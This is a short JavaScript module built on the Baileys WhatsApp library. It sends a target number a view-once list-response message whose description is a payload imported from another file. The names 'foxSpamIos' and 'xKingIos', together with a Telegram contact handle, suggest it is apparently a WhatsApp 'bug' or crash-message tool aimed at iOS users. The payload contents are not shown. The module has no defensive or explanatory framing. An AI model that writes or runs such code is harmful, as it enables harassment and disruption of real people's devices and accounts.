'use strict';
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');
const { proto } = require('@whiskeysockets/baileys');
const { foxKingIos } = require('./xKingIos.js');

async function foxSpamIos(foxspam, target){
	const msg = {
    "viewOnceMessage": {
      "message": {
        "listResponseMessage": {
          "title": "Telegram: @AGGS9",
          "listType": "SINGLE_SELECT",
          "singleSelectReply": {},
          "description": foxKingIos
        }
      }
    }
  };
  const allmsg = generateWAMessageFromContent(target, proto.Message.fromObject(msg), {});
  foxspam.relayMessage(target, allmsg.message, { messageId: allmsg.key.sender });
	}

module.exports = { foxSpamIos: foxSpamIos };
